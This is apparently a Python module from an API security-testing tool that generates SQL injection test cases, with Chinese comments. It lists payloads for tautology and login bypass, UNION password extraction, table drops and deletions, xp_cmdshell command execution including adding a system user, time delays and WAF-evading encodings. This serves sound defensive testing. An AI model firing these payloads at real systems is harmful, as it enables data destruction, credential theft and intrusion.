"""
SQL 注入专项检测模块
对字符串类型参数进行 SQL 注入专项测试，覆盖常用注入模式
"""

from typing import Dict, List, Any, Optional
from dataclasses import dataclass


@dataclass
class SQLInjectionTestCase:
    """SQL 注入测试用例"""
    param_name: str
    payload: str
    description: str
    severity: str = "high"  # high, medium, low


class SQLInjectionTestStrategy:
    """SQL 注入专项测试策略"""

    # 恒真条件类注入
    TAUTOLOGY_PATTERNS = [
        ("' OR '1'='1", "恒真条件（单引号）"),
        ("' OR '1'='1' --", "恒真 + SQL 注释（--）"),
        ("' OR '1'='1' #", "恒真 + SQL 注释（#）"),
        ("' OR '1'='1' /*", "恒真 + 块注释"),
        ("' OR 1=1 --", "数字恒真 + 注释"),
        ("' OR 'a'='a", "简单恒真"),
        ("' OR 1=1 LIMIT 1 --", "限制结果集"),
        ("1' OR '1'='1", "数字恒真变体"),
        ("\" OR \"1\"=\"1", "双引号恒真"),
        ("' OR '1'='1' OR '", "嵌套恒真"),
    ]

    # 数据操作类注入（DROP/DELETE/INSERT/UPDATE）
    DATA_MANIPULATION_PATTERNS = [
        ("'; DROP TABLE users; --", "DROP 表"),
        ("'; DELETE FROM users; --", "DELETE 数据"),
        ("'; DELETE FROM patients; --", "DELETE 患者数据"),
        ("'; DROP TABLE medical_records; --", "DROP 病历表"),
        ("'; INSERT INTO users (name) VALUES ('hacker'); --", "INSERT 注入"),
        ("'; UPDATE users SET password='hacked' WHERE id=1; --", "UPDATE 注入"),
        ("'; DROP TABLE orders; --", "DROP 订单表"),
        ("'; TRUNCATE TABLE audit_log; --", "TRUNCATE 表"),
    ]

    # UNION 注入类
    UNION_INJECTION_PATTERNS = [
        ("' UNION SELECT NULL, NULL, NULL --", "UNION 探测（3 列）"),
        ("' UNION SELECT NULL, NULL, NULL, NULL --", "UNION 探测（4 列）"),
        ("' UNION SELECT password, NULL, NULL FROM users --", "UNION 提取密码"),
        ("' UNION SELECT username, NULL, NULL FROM admins --", "UNION 提取管理员"),
        ("' UNION SELECT NULL, version(), NULL --", "UNION 提取版本"),
        ("' UNION ALL SELECT NULL, NULL --", "UNION ALL 探测"),
        ("1' UNION SELECT NULL, NULL, NULL --", "数字型 UNION"),
        ("' UNION SELECT CAST(version() AS VARCHAR); --", "UNION 类型转换"),
    ]

    # 系统命令/存储过程注入
    SYSTEM_PATTERNS = [
        ("'; EXEC xp_cmdshell('dir'); --", "xp_cmdshell 执行命令"),
        ("'; EXEC sp_executesql('SELECT * FROM users'); --", "sp_executesql 执行"),
        ("'; EXECUTE('sp_executesql', 'SELECT * FROM users'); --", "EXECUTE 执行"),
        ("'; EXEC master..xp_cmdshell 'net user hacker pass /add'; --", "添加系统用户"),
        ("'; WAITFOR DELAY '0:0:5'; --", "时间延迟注入"),
        ("'+(SELECT * FROM (SELECT SLEEP(5))a)+'", "时间延迟（MySQL）"),
        ("'; SELECT SLEEP(5); --", "MySQL 时间延迟"),
    ]

    # 认证绕过类
    AUTH_BYPASS_PATTERNS = [
        ("admin' --", "管理员绕过（注释）"),
        ("admin' #", "管理员绕过（哈希）"),
        ("admin' OR '1'='1", "管理员绕过（恒真）"),
        ("' OR 1=1 --", "通用绕过"),
        ("' OR '1'='1'/*", "通用绕过（块注释）"),
        ("' OR '1'='1' --", "通用绕过（横线注释）"),
        ("' OR '1'='1' #", "通用绕过（井号注释）"),
        ("' OR 'a'='a", "简单恒真"),
        ("' OR 1=1 LIMIT 1 --", "限制结果"),
        ("' OR 1=1 --", "恒等式"),
        ("' OR 1=1 #", "恒等式（井号）"),
        ("' OR 1=1 /*", "恒等式（块注释）"),
    ]

    # 联合探测类（ORDER BY、信息收集）
    RECON_PATTERNS = [
        ("1' ORDER BY 100 --", "ORDER BY 列数探测"),
        ("1' ORDER BY 50 --", "ORDER BY 列数探测"),
        ("1' ORDER BY 10 --", "ORDER BY 列数探测"),
        ("1' GROUP BY 1 --", "GROUP BY 探测"),
        ("1' HAVING 1=1 --", "HAVING 探测"),
        ("1' UNION SELECT @@version --", "版本探测"),
        ("1' UNION SELECT database() --", "数据库名探测"),
        ("1' UNION SELECT user() --", "用户探测"),
        ("1' UNION SELECT NULL, NULL --", "NULL 探测"),
        ("1' AND 1=1 --", "AND 条件探测"),
        ("1' AND 1=2 --", "AND 条件（恒假）"),
        ("1' AND '1'='1", "AND 恒真"),
    ]

    # 堆叠查询类
    STACKED_QUERY_PATTERNS = [
        ("'; SELECT * FROM users; --", "堆叠查询 SELECT"),
        ("'; INSERT INTO log (msg) VALUES ('test'); --", "堆叠查询 INSERT"),
        ("'; CALL proc_hello(); --", "调用存储过程"),
        ("'; SELECT SLEEP(5); --", "堆叠查询 + 延迟"),
        ("'; BEGIN TRANSACTION; DELETE FROM users; --", "事务 + DELETE"),
    ]

    # 编码变体（绕过 WAF）
    ENCODING_PATTERNS = [
        ("'%20OR%20'1'='1", "URL 编码"),
        ("%27%20OR%20%271%27%3D%271", "全 URL 编码"),
        ("' OR 1=1 --", "空格编码变体"),
        ("'/**/OR/**/'1'='1", "注释分隔"),
        ("'/*!OR*/'1'='1", "MySQL 注释变体"),
        ("' OR '1'/* */='1'", "混合注释"),
        ("chr(39)%20OR%20chr(39)%3D%271", "chr 编码"),
    ]

    ALL_PATTERNS = (
        TAUTOLOGY_PATTERNS +
        DATA_MANIPULATION_PATTERNS +
        UNION_INJECTION_PATTERNS +
        SYSTEM_PATTERNS +
        AUTH_BYPASS_PATTERNS +
        RECON_PATTERNS +
        STACKED_QUERY_PATTERNS +
        ENCODING_PATTERNS
    )

    # 严重性映射
    SEVERITY_MAP = {
        "DROP": "high",
        "DELETE": "high",
        "INSERT INTO": "high",
        "UPDATE": "high",
        "TRUNCATE": "high",
        "xp_cmdshell": "high",
        "EXEC": "high",
        "UNION SELECT password": "high",
        "UNION SELECT": "medium",
        "admin' --": "medium",
        "OR 1=1": "medium",
        "ORDER BY": "low",
        "版本": "low",
    }

    def generate(self, param_name: str, param_type: str = "string") -> List[SQLInjectionTestCase]:
        """
        生成 SQL 注入测试用例

        Args:
            param_name: 参数名称
            param_type: 参数类型（仅 string/str 类型产生注入用例）

        Returns:
            SQL 注入测试用例列表
        """
        if param_type.lower() not in ('string', 'str'):
            return []

        test_cases = []
        for payload, description in self.ALL_PATTERNS:
            severity = self._determine_severity(description)
            test_cases.append(SQLInjectionTestCase(
                param_name=param_name,
                payload=payload,
                description=description,
                severity=severity
            ))
        return test_cases

    def generate_by_category(self, param_name: str, category: str) -> List[SQLInjectionTestCase]:
        """
        按类别生成 SQL 注入测试用例

        Args:
            param_name: 参数名称
            category: 类别（tautology/data_manipulation/union/system/auth_bypass/recon/stacked/encoding）

        Returns:
            SQL 注入测试用例列表
        """
        category_map = {
            "tautology": self.TAUTOLOGY_PATTERNS,
            "data_manipulation": self.DATA_MANIPULATION_PATTERNS,
            "union": self.UNION_INJECTION_PATTERNS,
            "system": self.SYSTEM_PATTERNS,
            "auth_bypass": self.AUTH_BYPASS_PATTERNS,
            "recon": self.RECON_PATTERNS,
            "stacked": self.STACKED_QUERY_PATTERNS,
            "encoding": self.ENCODING_PATTERNS,
        }

        patterns = category_map.get(category, [])
        return [
            SQLInjectionTestCase(
                param_name=param_name,
                payload=payload,
                description=description,
                severity=self._determine_severity(description)
            )
            for payload, description in patterns
        ]

    def generate_high_severity_only(self, param_name: str) -> List[SQLInjectionTestCase]:
        """
        仅生成高危 SQL 注入测试用例（用于快速扫描）

        Args:
            param_name: 参数名称

        Returns:
            高危 SQL 注入测试用例列表
        """
        high_severity_patterns = [
            ("'; DROP TABLE users; --", "DROP 表"),
            ("'; DELETE FROM users; --", "DELETE 数据"),
            ("'; DROP TABLE medical_records; --", "DROP 病历表"),
            ("'; INSERT INTO users (name) VALUES ('hacker'); --", "INSERT 注入"),
            ("'; EXEC xp_cmdshell('dir'); --", "xp_cmdshell 执行"),
            ("'; EXECUTE('sp_executesql', 'SELECT * FROM users'); --", "EXECUTE 执行"),
            ("' UNION SELECT password, NULL, NULL FROM users --", "UNION 提取密码"),
            ("admin' --", "管理员绕过"),
            ("' OR '1'='1' --", "通用恒真绕过"),
        ]
        return [
            SQLInjectionTestCase(
                param_name=param_name,
                payload=payload,
                description=description,
                severity="high"
            )
            for payload, description in high_severity_patterns
        ]

    def _determine_severity(self, description: str) -> str:
        """根据描述确定漏洞严重性"""
        for key, severity in self.SEVERITY_MAP.items():
            if key in description:
                return severity
        return "medium"

    def get_all_payloads(self) -> List[str]:
        """获取所有 SQL 注入 payload（用于恶意请求检测）"""
        return [payload for payload, _ in self.ALL_PATTERNS]

    def get_payload_count(self) -> int:
        """获取总 payload 数量"""
        return len(self.ALL_PATTERNS)